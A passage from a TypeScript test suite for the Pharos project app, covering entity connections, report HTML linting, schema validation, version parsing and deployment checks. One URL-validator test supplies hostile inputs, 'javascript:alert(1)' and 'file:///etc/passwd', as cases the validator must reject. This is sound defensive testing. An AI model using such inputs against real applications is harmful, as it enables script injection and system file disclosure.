      updatedAt: '2026-12-08',
    };
    const doc1 = {
      id: 'doc_1',
      projectId: 'prj_1',
      folder: 'Reviews',
      title: 'Review Report',
      kind: 'report' as const,
      summary: 'Summary',
      takeaway: 'Takeaway',
      certainty: 'confirmed' as const,
      html: '<main><h1>Ok</h1></main>',
      sourceFileIds: ['file_1'],
      qualityWarnings: [],
      pinned: false,
      updatedAt: '2026-12-09',
    };
    const dec1 = {
      id: 'dec_1',
      projectId: 'prj_1',
      documentId: 'doc_1',
      title: 'Approve?',
      context: 'Context',
      options: [
        { id: 'yes', label: 'Yes', summary: 'Ship it' },
        { id: 'no', label: 'No', summary: 'Hold' },
      ],
      status: 'open' as const,
      sourceFileIds: ['file_2'],
      updatedAt: '2026-12-09',
    };
    const file1 = {
      id: 'file_1',
      projectId: 'prj_1',
      name: 'proof.pdf',
      folder: 'Evidence',
      fileType: 'pdf' as const,
      sizeLabel: '10 KB',
      certainty: 'confirmed' as const,
      summary: 'Proof',
      previewSections: [],
      updatedAt: '2026-12-09',
    };
    const file2 = {
      id: 'file_2',
      projectId: 'prj_1',
      name: 'ledger.csv',
      folder: 'Evidence',
      fileType: 'spreadsheet' as const,
      sizeLabel: '2 KB',
      certainty: 'sourced' as const,
      summary: 'Notes',
      previewSections: [],
      updatedAt: '2026-12-09',
    };
    const input = {
      stages: [stage1, stage2],
      items: [item1, item2, itemArchived],
      documents: [doc1],
      decisions: [dec1],
      files: [file1, file2],
    };

    // Report sees linked active tasks, decisions, union of report+decision files, and unambiguous stage
    const repConn = computeConnections(input, { kind: 'report', id: 'doc_1' });
    expect(repConn.tasks.map((t) => t.id)).toEqual(['itm_1', 'itm_2']);
    expect(repConn.decisions.map((d) => d.id)).toEqual(['dec_1']);
    expect(repConn.files.map((f) => f.id)).toEqual(['file_1', 'file_2']);
    expect(repConn.stage?.id).toBe('stg_1');

    // includeArchived surfaces archived task and drops unambiguous stage (since stg_1 & stg_2 both appear)
    const repConnAll = computeConnections(
      input,
      { kind: 'report', id: 'doc_1' },
      { includeArchived: true },
    );
    expect(repConnAll.tasks.map((t) => t.id)).toEqual(['itm_1', 'itm_2', 'itm_arch']);
    expect(repConnAll.stage).toBeNull();

    // Task sees upstream, excludes archived downstream, sees report, 1-hop decision, and direct evidence file
    const taskConn = computeConnections(input, { kind: 'task', id: 'itm_2' });
    expect(taskConn.upstreamTasks.map((t) => t.id)).toEqual(['itm_1']);
    expect(taskConn.downstreamTasks).toEqual([]);
    expect(taskConn.reports.map((r) => r.id)).toEqual(['doc_1']);
    expect(taskConn.decisions.map((d) => d.id)).toEqual(['dec_1']);
    expect(taskConn.files.map((f) => f.id)).toEqual(['file_2']);

    // Decision sees linked report, 1-hop tasks, union of decision+report files, and inferred stage
    const decConn = computeConnections(input, { kind: 'decision', id: 'dec_1' });
    expect(decConn.reports.map((r) => r.id)).toEqual(['doc_1']);
    expect(decConn.tasks.map((t) => t.id)).toEqual(['itm_1', 'itm_2']);
    expect(decConn.files.map((f) => f.id)).toEqual(['file_2', 'file_1']);
    expect(decConn.stage?.id).toBe('stg_1');

    // File sees citing reports, tasks, and decisions
    const f1Conn = computeConnections(input, { kind: 'file', id: 'file_1' });
    expect(f1Conn.reports.map((r) => r.id)).toEqual(['doc_1']);
    expect(f1Conn.tasks.map((t) => t.id)).toEqual(['itm_1']);
    expect(f1Conn.decisions).toEqual([]);

    const f2Conn = computeConnections(input, { kind: 'file', id: 'file_2' });
    expect(f2Conn.tasks.map((t) => t.id)).toEqual(['itm_2']);
    expect(f2Conn.decisions.map((d) => d.id)).toEqual(['dec_1']);

    // Unknown entity returns clean empty result
    const missing = computeConnections(input, { kind: 'report', id: 'doc_missing' });
    expect(missing.projectId).toBeNull();
    expect(missing.totalCount).toBe(0);
  });

  it('injects openItem bridge alongside openFile when normalizing report HTML', () => {
    const normalized = normalizeVisualReportHtml(
      '<main class="page pharos-editorial"><h1>Bridge</h1><button data-item-id="itm_1">Task</button></main>',
      'Bridge',
    );
    expect(normalized).toContain('pharos:open-item');
    expect(normalized).toContain('data-item-id');
    expect(normalized).toContain('measureContentHeight');
    expect(normalized).toContain('var isTrustedRecent = (Date.now() - lastClickAt) <= 500;');
  });

  it('builds actionable first-pass lint hints including concrete sourceFileIds examples', () => {
    const lint = lintVisualReportHtml(
      '<main><h1>Plain text report</h1><p>Just a paragraph with doc_leak_123 inside.</p></main>',
      { takeaway: 'Short', sourceFileIds: ['file_alpha', 'file_beta'] },
    );
    const hints = buildReportLintHints(lint.warnings, {
      sourceFileIds: ['file_alpha', 'file_beta'],
    });
    expect(hints.some((h) => h.includes('data-pharos-diagram'))).toBe(true);
    expect(hints.some((h) => h.includes('data-file-id="file_alpha"'))).toBe(true);
    expect(hints.some((h) => h.includes('human-readable titles'))).toBe(true);
  });

  it('flags activity-log work diaries without false positives on reader-first briefs or collapsed details', () => {
    // 1. Activity-log headline
    const headlineLog = lintVisualReportHtml(
      '<main class="page pharos-editorial"><h1>Summary of work completed today</h1><div class="kpis"><div class="kpi"><div class="val">4</div><div class="lab">Files edited</div></div></div></main>',
      { takeaway: 'Completed player edits and updated tests.' },
    );
    expect(headlineLog.warnings.some((w) => /activity log/i.test(w))).toBe(true);
    expect(
      buildReportLintHints(headlineLog.warnings).some((h) => h.includes('WRITING-CRAFT.md')),
    ).toBe(true);

    // 2. Two diary/changelog section titles
    const sectionLog = lintVisualReportHtml(
      `<main class="page pharos-editorial">
        <h1>Release Update</h1>
        <div class="kpis"><div class="kpi"><div class="val">3</div><div class="lab">Changes</div></div></div>
        <section class="sec" data-section="What I did"><h2>What I did</h2><p>Updated styles.</p></section>
        <section class="sec" data-section="Files changed"><h2>Files changed</h2><p>Two files.</p></section>
      </main>`,
      { takeaway: 'Updated report styles and stylesheets for this sprint.' },
    );
    expect(sectionLog.warnings.some((w) => /activity log/i.test(w))).toBe(true);

    // 3. Four first-person implementation bullets outside <details>
    const proseLog = lintVisualReportHtml(
      `<main class="page pharos-editorial">
        <h1>Player Refresh</h1>
        <div class="kpis"><div class="kpi"><div class="val">1</div><div class="lab">Player</div></div></div>
        <section class="sec" data-section="Delivery">
          <h2>Delivery</h2>
          <ul>
            <li>I updated the player CSS variables for dark mode contrast.</li>
            <li>I edited the bridge script to move buttons into a drawer.</li>
            <li>I added unit tests for the new reference chip layout.</li>
            <li>I ran the build and verified all workspace test suites.</li>
          </ul>
        </section>
      </main>`,
      { takeaway: 'Player chrome now follows Swiss guidelines.' },
    );
    expect(proseLog.warnings.some((w) => /activity log/i.test(w))).toBe(true);

    // 4. Clean reader-first executive brief with technical appendix tucked inside <details> -> 0 warnings!
    const executiveBrief = lintVisualReportHtml(
      `<main class="page pharos-editorial">
        <h1>Embedded videos now match Pharos's Swiss editorial frame</h1>
        <p class="lead">Developer controls tuck cleanly into an Options drawer while chapters follow a calm hairline index.</p>
        <div class="kpis">
          <div class="kpi"><div class="val">3</div><div class="lab">Player types unified</div></div>
          <div class="kpi"><div class="val">0</div><div class="lab">Dark-mode contrast breaks</div></div>
        </div>
        <section class="sec" data-section="Why the previous controls broke Swiss rules">
          <h2><span class="sec-num">1</span>Why the previous controls broke Swiss rules</h2>
          <p>Toolbar rows and wrapping layout chips competed with the stage and broke dark mode.</p>
        </section>
        <section class="sec" data-section="Verification log">
          <h2><span class="sec-num">2</span>Verification log</h2>
          <p>All visual regression checks pass across light and dark modes.</p>
          <details>
            <summary>Implementation trail</summary>
            <ul>
              <li>I updated the player stylesheets for consistent dark mode tokens.</li>
              <li>I edited the runtime enhancer to format scene buttons cleanly.</li>
              <li>I added JSDOM verification for drawer and chapter behavior.</li>
              <li>I ran the full four-package test suite after building.</li>
            </ul>
          </details>
        </section>
      </main>`,
      { takeaway: 'Embedded video players now share one calm Swiss frame and hairline chapter index.' },
    );
    expect(executiveBrief.warnings).toEqual([]);

    // 5. Codex R1 regression checks:
    // - Omitted </li> tags still caught linearly
    const unclosedListLog = lintVisualReportHtml(
      `<main class="page pharos-editorial">
        <h1>Update</h1>
        <div class="kpis"><div class="kpi"><div class="val">1</div><div class="lab">Item</div></div></div>
        <ul>
          <li>I updated the report player stylesheets for dark mode.
          <li>I edited the bridge script to collapse options cleanly.
          <li>I added unit tests for the new reference strips.
          <li>I ran the build and verified all tests pass cleanly.
        </ul>
      </main>`,
      { takeaway: 'Player styling updated cleanly.' },
    );
    expect(unclosedListLog.warnings.some((w) => /activity log/i.test(w))).toBe(true);

    // - Single <section data-section="Verification log"><h2>1. Verification log</h2></section> must count ONCE (0 warnings)
    // - Genuine executive headlines starting with "Activity log exports..." or "Changelog alerts..." must NOT false-positive
    // - Nested <details> blocks containing first-person notes must stay fully excluded
    const genuineConclusion = lintVisualReportHtml(
      `<main class="page pharos-editorial">
        <h1>Activity log exports now include failed sign-ins</h1>
        <p class="lead">Security teams can audit failed login attempts directly from weekly exports.</p>
        <div class="kpis"><div class="kpi"><div class="val">100%</div><div class="lab">Auth events captured</div></div></div>
        <section class="sec" data-section="Verification log">
          <h2>1. Verification log</h2>
          <p>Export integrity verified against 12,000 synthetic auth events.</p>
          <details>
            <summary>Outer appendix</summary>
            <details><summary>Inner notes</summary><p>Nested detail.</p></details>
            <ul>
              <li>I updated the export formatter for failed sign-in rows.</li>
              <li>I edited the CSV writer to preserve timezone offsets.</li>
              <li>I added fixture coverage for malformed headers.</li>
              <li>I ran the full verification suite after rebasing.</li>
            </ul>
          </details>
        </section>
      </main>`,
      { takeaway: 'Changelog alerts reduce missed upgrades by 40% across active workspaces.' },
    );
    expect(genuineConclusion.warnings).toEqual([]);

    // - Custom-bridge Impulse & citation reports still receive standalone media runtime (and refresh stale ones)
    const customBridgeImpulse = `<!doctype html><html><body><main class="page pharos-editorial">
      <div data-pharos-impulse="1"><div id="x_wrap"><div id="x_frame"></div></div></div>
      <script>window.parent.postMessage({type:'pharos:open-file'},'*');window.parent.postMessage({type:'pharos:height',height:300},'*');</script>
      <script data-pharos-media-runtime="1">/* stale */</script>
    </main></body></html>`;
    const normalizedCustom = normalizeVisualReportHtml(customBridgeImpulse, 'Custom Impulse');
    expect(normalizedCustom).toContain('enhanceImpulsePlayers');
    expect(normalizedCustom).not.toContain('/* stale */');
  });

  it('includes Swiss player skin, cover thumbnail rules, and compact reference strip rules without transparent in light-only mode', () => {
    const wrapped = withPharosFrameStyle(
      '<main class="page pharos-editorial"><h1>Check</h1><div class="refs"><span class="refs-label">References</span><button type="button" data-file-id="file_1">Terms.md</button></div></main>',
    );
    expect(wrapped).toContain('.pharos-editorial .refs');
    // A plain list marked .refs stacks one item per line; the flex button row would overlap its bullets.
    const rowRule = wrapped.indexOf(':where(.pharos-editorial .refs){display:flex');
    const listRule = wrapped.indexOf(
      ':where(.pharos-editorial ul.refs,.pharos-editorial ol.refs){display:block',
    );
    expect(rowRule).toBeGreaterThan(-1);
    expect(listRule).toBeGreaterThan(rowRule);
    expect(wrapped).toContain('[data-pharos-ref-row="1"]');
    expect(wrapped).toContain('[data-pharos-player-skinned="1"]');
    expect(wrapped).toContain('[data-pharos-player-slot="cover"]');
    expect(wrapped).toContain('--ph-pl-ink');

    // Light-only frame style preserves zero literal `transparent` keywords
    const lightWrapped = withPharosFrameStyle('<main><h1>Light Only</h1></main>');
    const lightFrameStyle = lightWrapped.match(
      /<style[^>]*data-pharos-light-only="1"[^>]*>([\s\S]*?)<\/style>/i,
    );
    expect(lightFrameStyle).toBeTruthy();
    expect(lightFrameStyle![1]).not.toMatch(/\btransparent\b/i);

    // Reference extraction captures both desktop and mobile Impulse cover poster file IDs
    const refs = extractReportReferences(
      '<section data-pharos-impulse="1" data-pharos-poster="/api/files/file_thumb_16x9/content" data-pharos-poster-mobile="/api/files/file_thumb_9x16/content"><div data-impulse-poster-mobile="/api/files/file_thumb_alt/content"></div></section>',
    );
    expect(refs.fileIds).toEqual(
      expect.arrayContaining(['file_thumb_16x9', 'file_thumb_9x16', 'file_thumb_alt']),
    );
  });

  it('strictly rejects any PII or unexpected keys on FrictionEventInputSchema', () => {
    expect(
      FrictionEventInputSchema.safeParse({
        kind: 'quick_back',
        routeKind: 'portfolio',
        fromRouteKind: 'project',
        durationMs: 1200,
      }).success,
    ).toBe(true);
    expect(
      FrictionEventInputSchema.safeParse({
        kind: 'findbox_abandon',
        routeKind: 'inbox',
        query: 'must fail',
      }).success,
    ).toBe(false);
  });

  it('resolves explicit stage versions and conservatively detects versions from existing stage titles', () => {
    expect(resolveStageVersion({ title: 'M6 · v0.4 Roadmap', version: 'v0.4-rc1' })).toEqual({
      label: 'v0.4-rc1',
      source: 'explicit',
    });
    expect(resolveStageVersion({ title: 'M6 · v0.4 Roadmap' })).toEqual({
      label: 'v0.4',
      source: 'inferred',
    });
    expect(resolveStageVersion({ title: 'Gaps from the v1 review' })).toEqual({
      label: 'v1',
      source: 'inferred',
    });
    expect(resolveStageVersion({ title: 'Release 2.1 Rollout' })).toEqual({
      label: 'v2.1',
      source: 'inferred',
    });
    expect(resolveStageVersion({ title: 'Ship 1.2.0-beta.1' })).toEqual({
      label: 'v1.2.0-beta.1',
      source: 'inferred',
    });
    expect(resolveStageVersion({ title: 'V0.4 · (v2.0-rc.1) [notes]' })).toEqual({
      label: 'v0.4',
      source: 'inferred',
    });
    expect(resolveStageVersion({ title: 'Wrapped (v2.0-rc.1)' })).toEqual({
      label: 'v2.0-rc.1',
      source: 'inferred',
    });
    expect(resolveStageVersion({ title: 'Explicit wins', version: '  v3.0  ' })).toEqual({
      label: 'v3.0',
      source: 'explicit',
    });
    // Must not false-positive on milestone numbers, phases, hyphenated or dotted dates, plain decimals, or long strings
    expect(resolveStageVersion({ title: 'M1 · Prototype' })).toBeNull();
    expect(resolveStageVersion({ title: 'Phase 2 · 2026-12-15 Launch' })).toBeNull();
    expect(resolveStageVersion({ title: 'Phase 2 · 2026.12.15 Launch' })).toBeNull();
    expect(resolveStageVersion({ title: 'Cutover 15.12.2026 final' })).toBeNull();
    expect(resolveStageVersion({ title: 'Cutover 12.15.2026 final' })).toBeNull();
    expect(resolveStageVersion({ title: '1.5x throughput target' })).toBeNull();
    expect(resolveStageVersion({ title: 'a'.repeat(500) })).toBeNull();

    expect(
      UpsertStageInputSchema.safeParse({
        id: 'stg_1',
        title: 'M1',
        order: 0,
        status: 'done',
        summary: 'Done',
        version: 'v'.repeat(40),
      }).success,
    ).toBe(true);
    expect(
      UpsertStageInputSchema.safeParse({
        id: 'stg_1',
        title: 'M1',
        order: 0,
        status: 'done',
        summary: 'Done',
        version: 'v'.repeat(41),
      }).success,
    ).toBe(false);
    expect(
      UpsertStageInputSchema.safeParse({
        id: 'stg_1',
        title: 'M1',
        order: 0,
        status: 'done',
        summary: 'Done',
        version: null,
      }).success,
    ).toBe(true);
    expect(
      UpsertStageInputSchema.safeParse({
        id: 'stg_1',
        title: 'M1',
        order: 0,
        status: 'done',
        summary: 'Done',
        version: '   ',
      }).success,
    ).toBe(false);
  });

  it('validates deployment URLs, normalizes canonical pipeline order with zones & cloud, and computes version/SHA parity', () => {
    expect(isSafeDeploymentUrl('https://app.example.com/api/health')).toBe(true);
    expect(isSafeDeploymentUrl('http://127.0.0.1:4310')).toBe(true);
    expect(isSafeDeploymentUrl('javascript:alert(1)')).toBe(false);
    expect(isSafeDeploymentUrl('https://user:pass@example.com/health')).toBe(false);
    expect(isSafeDeploymentUrl('file:///etc/passwd')).toBe(false);

    const normalized = normalizeProjectDeployments([
      { key: 'cloud_production', zone: 'Cloud', status: 'planned', updatedAt: '2026-12-15T00:00:00Z' },
      { key: 'remote_production', zone: 'Cluster', status: 'healthy', version: 'v0.3.0', updatedAt: '2026-12-15T00:00:00Z' },
      { key: 'local_dev', status: 'healthy', version: 'v0.3.1', updatedAt: '2026-12-15T00:00:00Z' },
      { key: 'remote_stage', zone: 'Cluster', status: 'healthy', version: 'v0.3.0', updatedAt: '2026-12-15T00:00:00Z' },
    ]);
    expect(normalized.map((e) => e.key)).toEqual([
      'local_dev',
      'remote_stage',
      'remote_production',
      'cloud_production',
    ]);

    expect(
      compareDeploymentParity(
        { status: 'healthy', version: 'v0.3.0', commitSha: '3c84aac' },
        { status: 'healthy', version: 'v0.3.0', commitSha: '3c84aac998877665544332211' },
      ),
    ).toBe('in_sync');
    expect(
      compareDeploymentParity(
        { status: 'healthy', version: 'v0.3.0', commitSha: 'aaaa111' },
        { status: 'healthy', version: 'v0.3.0', commitSha: '3c84aac' },
      ),
    ).toBe('differs');
    expect(
      compareDeploymentParity(
        { status: 'healthy', version: 'v0.3.0', commitSha: '3c84aac' },
        { status: 'healthy', version: 'v0.4.0', commitSha: '3c84aac' },
      ),
    ).toBe('differs');
    expect(
      compareDeploymentParity(
        { status: 'not_configured', version: 'v0.3.0' },
        { status: 'healthy', version: 'v0.3.0' },
      ),
    ).toBe('none');
    expect(
      compareDeploymentParity(
        { status: 'planned', version: 'v1.0.0' },
        { status: 'healthy', version: 'v0.3.0' },
      ),
    ).toBe('none');
  });

  it('uses paint-only zero-layout-shift rules for report update highlights and out-of-flow badges', () => {
    const changeRules = PHAROS_FRAME_STYLE.split('\n').filter((line) =>
      line.includes('data-pharos-change') || line.includes('data-pharos-block-change') || line.includes('.pharos-change-badge'),
    );
    const joined = changeRules.join('\n');
    expect(joined).toContain('position:absolute');
    expect(joined).toContain('box-shadow:0 0 0 3px var(--ph-chg-block-bg)');
    expect(joined).not.toMatch(/\[data-pharos-(?:block-)?change[^\n]*border-left:/);
    expect(joined).not.toMatch(/\[data-pharos-(?:block-)?change[^\n]*padding(?:-left)?:/);
    expect(PHAROS_FRAME_STYLE_LIGHT_ONLY).not.toContain('transparent');
  });

  it('preserves document wiki fields, explicit nulls and omission across both publish contracts', () => {
    const input = {
      projectId: 'project',
      topic: 'Architecture',
      title: 'Data flow',
      summary: 'Flow summary',
      takeaway: 'Main takeaway',
      html: '<main>Data flow</main>',
    };
    const links = { parentDocumentId: 'root', supersededBy: 'revision', sortOrder: -2 };
    const clear = { parentDocumentId: null, supersededBy: null, sortOrder: null };
    for (const schema of [PublishDocumentInputSchema, PublishDocumentMcpInputSchema]) {
      expect(schema.parse(input)).toEqual(input);
      expect(schema.parse({ ...input, ...links })).toMatchObject(links);
      expect(schema.parse({ ...input, ...clear })).toMatchObject(clear);
      expect(schema.safeParse({ ...input, sortOrder: 1.5 }).success).toBe(false);
      expect(schema.safeParse({ ...input, parentDocumentId: ' ' }).success).toBe(false);
      expect(schema.safeParse({ ...input, supersededBy: '' }).success).toBe(false);
    }

    const record = {
      ...input,
      id: 'page',
      folder: 'Architecture',
      kind: 'report',
      certainty: 'sourced',
      updatedAt: '2026-12-21',
    };
    expect(DocumentSchema.safeParse(record).success).toBe(true);
    expect(DocumentSchema.parse({ ...record, ...links })).toMatchObject(links);
    expect(DocumentSchema.parse({ ...record, ...clear, sortOrder: 0 })).toMatchObject({
      ...clear,
      sortOrder: 0,
    });
    expect(DocumentSchema.safeParse({ ...record, sortOrder: null }).success).toBe(false);
    expect(DocumentSchema.safeParse({ ...record, sortOrder: 1.5 }).success).toBe(false);
  });

  it('only accepts wiki metadata when publishing or finalizing a staged upload', () => {
    for (const key of ['parentDocumentId', 'sortOrder', 'supersededBy']) {
      const prepare = { byteLength: 123, sha256: 'a'.repeat(64) };
      expect(
        PublishDocumentMcpInputSchema.safeParse({
          projectId: 'project',
          prepareHtmlUpload: prepare,
          [key]: null,
        }).success,
      ).toBe(false);
    }
  });

  it('validates all three mutually exclusive PublishDocumentMcpInputSchema modes cleanly', () => {
    const validSha = 'a'.repeat(64);
    // Mode 1: inline HTML
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        topic: 'Briefs',
        title: 'Inline Report',
        summary: 'Short summary',
        takeaway: 'Main takeaway',
        html: '<main class="page pharos-editorial"><h1>Inline Report</h1></main>',
      }).success,
    ).toBe(true);

    // Mode 2: prepareHtmlUpload
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        id: 'doc_existing',
        prepareHtmlUpload: { byteLength: 267_184, sha256: validSha },
      }).success,
    ).toBe(true);

    // Mode 3: finalize via htmlUploadId
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        id: 'doc_existing',
        topic: 'Briefs',
        title: 'Staged Report',
        summary: 'Short summary',
        takeaway: 'Main takeaway',
        htmlUploadId: 'ru_abc123456789',
      }).success,
    ).toBe(true);

    // Reject missing mode, mixed modes, publish metadata on prepare, bad sha256, and oversized byteLength
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        topic: 'Briefs',
        title: 'No HTML',
        summary: 'Summary',
        takeaway: 'Takeaway',
      }).success,
    ).toBe(false);
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        topic: 'Briefs',
        title: 'Mixed',
        summary: 'Summary',
        takeaway: 'Takeaway',
        html: '<main><h1>Hi</h1></main>',
        htmlUploadId: 'ru_abc123456789',
      }).success,
    ).toBe(false);
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        title: 'Unexpected on prepare',
        prepareHtmlUpload: { byteLength: 1024, sha256: validSha },
      }).success,
    ).toBe(false);
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        prepareHtmlUpload: { byteLength: 1024, sha256: 'not-a-sha256' },
      }).success,
    ).toBe(false);
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        prepareHtmlUpload: { byteLength: 1_500_001, sha256: validSha },
      }).success,
    ).toBe(false);
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        htmlUploadId: 'ru_abc123456789',
      }).success,
    ).toBe(false);
    // Reject `agent` during prepareHtmlUpload, trim whitespace IDs, and accept exact 1,500,000 byte limit
    expect(
      PublishDocumentMcpInputSchema.safeParse({
        projectId: 'prj_demo',
        agent: 'codex',
        prepareHtmlUpload: { byteLength: 1024, sha256: validSha },
      }).success,
    ).toBe(false);
    const trimmedPrepare = PublishDocumentMcpInputSchema.parse({
      projectId: 'prj_demo',
      id: '  doc_trimmed  ',
      prepareHtmlUpload: { byteLength: 1_500_000, sha256: validSha },
    });
    expect(trimmedPrepare.id).toBe('doc_trimmed');
  });
});
